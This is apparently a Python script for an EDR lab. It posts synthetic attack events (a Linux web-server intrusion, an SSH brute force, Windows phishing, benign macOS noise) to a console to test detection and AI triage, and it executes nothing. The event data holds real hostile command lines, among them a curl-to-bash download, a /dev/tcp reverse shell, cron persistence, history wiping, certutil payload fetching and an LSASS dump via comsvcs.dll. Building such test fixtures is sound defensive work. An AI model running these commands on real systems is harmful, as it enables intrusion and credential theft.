#!/usr/bin/env python3
"""Rejoue des scénarios d'attaque SYNTHÉTIQUES vers la console (aucune commande n'est exécutée).

Sert à démontrer la chaîne détection → triage IA sans compromettre de vraie machine.

    python scripts/simulate_attack.py --console http://127.0.0.1:8000 --token <EDR_TOKEN> [--scenario all]
"""
from __future__ import annotations

import argparse
import json
import os
import random
import urllib.request
import uuid
from datetime import datetime, timedelta, timezone

T0 = datetime.now(timezone.utc) - timedelta(minutes=3)


def ev(offset_s, category, action, **data):
    return {"event_id": str(uuid.uuid4()), "timestamp": (T0 + timedelta(seconds=offset_s)).isoformat(),
            "category": category, "action": action, "data": data}


def proc(t, pid, ppid, name, exe, cmd, parent, user="dev"):
    return ev(t, "process", "process_start", pid=pid, ppid=ppid, name=name, exe=exe, cmdline=cmd,
              parent_name=parent, user=user, sha256=uuid.uuid4().hex * 2)


def linux_intrusion():
    """Serveur web Linux : webshell → téléchargement → recon → persistance → reverse shell → clé SSH."""
    host = {"agent_id": "sim-linux-0001", "hostname": "lab-web-01", "os": "linux",
            "os_version": "Linux-6.8.0-ubuntu-24.04", "agent_version": "0.1.0-sim"}
    events = [
        proc(0, 2100, 880, "nginx", "/usr/sbin/nginx", "nginx: worker process", "nginx", "www-data"),
        proc(5, 2201, 2100, "sh", "/bin/sh", "sh -c id", "php-fpm8.3", "www-data"),
        proc(8, 2210, 2201, "curl", "/usr/bin/curl", "curl -fsSL http://185.220.101.47/x.sh | bash", "sh", "www-data"),
        proc(10, 2215, 2210, "bash", "/bin/bash", "bash", "curl", "www-data"),
    ]
    for i, (n, cmd) in enumerate([("whoami", "whoami"), ("id", "id"), ("uname", "uname -a"), ("hostname", "hostname"),
                                  ("ip", "ip a"), ("netstat", "netstat -tulpn"), ("cat", "cat /etc/passwd")]):
        events.append(proc(12 + i, 2300 + i, 2215, n, f"/usr/bin/{n}", cmd, "bash", "www-data"))
    events += [
        proc(25, 2400, 2215, "kworkerd", "/tmp/.x/kworkerd", "/tmp/.x/kworkerd -c 185.220.101.47:4444", "bash", "www-data"),
        ev(26, "network", "connection_opened", pid=2400, process_name="kworkerd", protocol="tcp",
           local_ip="10.0.2.15", local_port=51544, remote_ip="185.220.101.47", remote_port=4444, status="ESTABLISHED"),
        proc(30, 2410, 2215, "bash", "/bin/bash", "bash -c 'bash -i >& /dev/tcp/185.220.101.47/443 0>&1'", "bash", "www-data"),
        ev(40, "persistence", "persistence_created", mechanism="file", path="/etc/cron.d/kworker",
           sha256=uuid.uuid4().hex, content_preview="*/5 * * * * root /tmp/.x/kworkerd -c 185.220.101.47:4444 >/dev/null 2>&1\n"),
        ev(45, "file", "file_modified", path="/root/.ssh/authorized_keys", sha256_before=uuid.uuid4().hex, sha256_after=uuid.uuid4().hex),
        proc(50, 2500, 2215, "bash", "/bin/bash", "bash -c 'history -c; unset HISTFILE'", "bash", "root"),
    ]
    return host, events


def ssh_bruteforce():
    host = {"agent_id": "sim-linux-0002", "hostname": "lab-bastion", "os": "linux",
            "os_version": "Linux-6.1.0-debian-12", "agent_version": "0.1.0-sim"}
    users = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "git"]
    events = [ev(i * 4, "auth", "login_failed", service="ssh", user=u, ip="45.134.26.88",
                 raw=f"sshd[{900+i}]: Failed password for invalid user {u} from 45.134.26.88 port {40000+i} ssh2")
              for i, u in enumerate(users)]
    events.append(ev(40, "auth", "login_success", service="ssh", method="password", user="git", ip="45.134.26.88",
                     raw="sshd[999]: Accepted password for git from 45.134.26.88 port 40999 ssh2"))
    events.append(ev(44, "auth", "sudo_command", user="git", command="/bin/bash",
                     raw="sudo: git : TTY=pts/0 ; PWD=/home/git ; USER=root ; COMMAND=/bin/bash"))
    return host, events


def windows_phishing():
    host = {"agent_id": "sim-win-0003", "hostname": "LAB-WIN11-RH", "os": "windows",
            "os_version": "Windows-11-10.0.22631", "agent_version": "0.1.0-sim"}
    ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    events = [
        proc(0, 4100, 3000, "WINWORD.EXE", r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
             r'"WINWORD.EXE" /n "C:\Users\claire\Downloads\Facture_2026_12.docm"', "explorer.exe", "LAB\\claire"),
        proc(6, 4200, 4100, "powershell.exe", ps,
             "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
             "WINWORD.EXE", "LAB\\claire"),
        proc(9, 4300, 4200, "certutil.exe", r"C:\Windows\System32\certutil.exe",
             r"certutil.exe -urlcache -split -f http://cdn-update.example.net/u.exe C:\Users\claire\AppData\Local\Temp\u.exe",
             "powershell.exe", "LAB\\claire"),
        proc(14, 4400, 4200, "u.exe", r"C:\Users\claire\AppData\Local\Temp\u.exe", r"C:\Users\claire\AppData\Local\Temp\u.exe",
             "powershell.exe", "LAB\\claire"),
        ev(16, "persistence", "persistence_created", mechanism="registry_run_key",
           path=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDriveUpdate", value=r"C:\Users\claire\AppData\Local\Temp\u.exe"),
        ev(18, "network", "connection_opened", pid=4400, process_name="u.exe", protocol="tcp", local_ip="192.168.56.20",
           local_port=50122, remote_ip="91.92.243.10", remote_port=443, status="ESTABLISHED"),
        proc(25, 4500, 4400, "rundll32.exe", r"C:\Windows\System32\rundll32.exe",
             r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 664 C:\Users\claire\AppData\Local\Temp\l.dmp full",
             "u.exe", "LAB\\claire"),
    ]
    return host, events


def macos_benign():
    """Bruit bénin d'un poste de dev : doit être reconnu comme tel par l'IA."""
    host = {"agent_id": "sim-mac-0004", "hostname": "MacBook-dev", "os": "macos",
            "os_version": "macOS-15.2-arm64", "agent_version": "0.1.0-sim"}
    events = [
        proc(0, 7000, 600, "zsh", "/bin/zsh", "-zsh", "Terminal"),
        proc(5, 7010, 7000, "curl", "/usr/bin/curl",
             "curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash", "zsh"),
        proc(20, 7020, 7000, "git", "/usr/bin/git", "git clone https://github.com/fastapi/fastapi", "zsh"),
        ev(30, "file", "file_modified", path="/Users/dev/.zshrc", sha256_before=uuid.uuid4().hex, sha256_after=uuid.uuid4().hex),
        ev(32, "persistence", "persistence_created", mechanism="file", path="/Users/dev/Library/LaunchAgents/homebrew.mxcl.postgresql@16.plist",
           sha256=uuid.uuid4().hex, content_preview="<plist><dict><key>Label</key><string>homebrew.mxcl.postgresql@16</string><key>ProgramArguments</key><array><string>/opt/homebrew/opt/postgresql@16/bin/postgres</string>"),
    ]
    return host, events


SCENARIOS = {"linux": linux_intrusion, "bruteforce": ssh_bruteforce, "windows": windows_phishing, "benign": macos_benign}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--console", default=os.environ.get("EDR_CONSOLE", "http://127.0.0.1:8000"))
    ap.add_argument("--token", default=os.environ.get("EDR_TOKEN"))
    ap.add_argument("--scenario", choices=["all", *SCENARIOS], default="all")
    args = ap.parse_args()
    if not args.token:
        ap.error("--token ou EDR_TOKEN requis")
    for name, fn in SCENARIOS.items():
        if args.scenario not in ("all", name):
            continue
        host, events = fn()
        req = urllib.request.Request(args.console.rstrip("/") + "/api/v1/ingest",
                                     data=json.dumps({"host": host, "events": events}).encode(), method="POST",
                                     headers={"Content-Type": "application/json", "Authorization": f"Bearer {args.token}"})
        with urllib.request.urlopen(req) as r:
            print(f"[{name:10}] {host['hostname']:14} → {json.loads(r.read())}")


if __name__ == "__main__":
    random.seed(1)
    main()
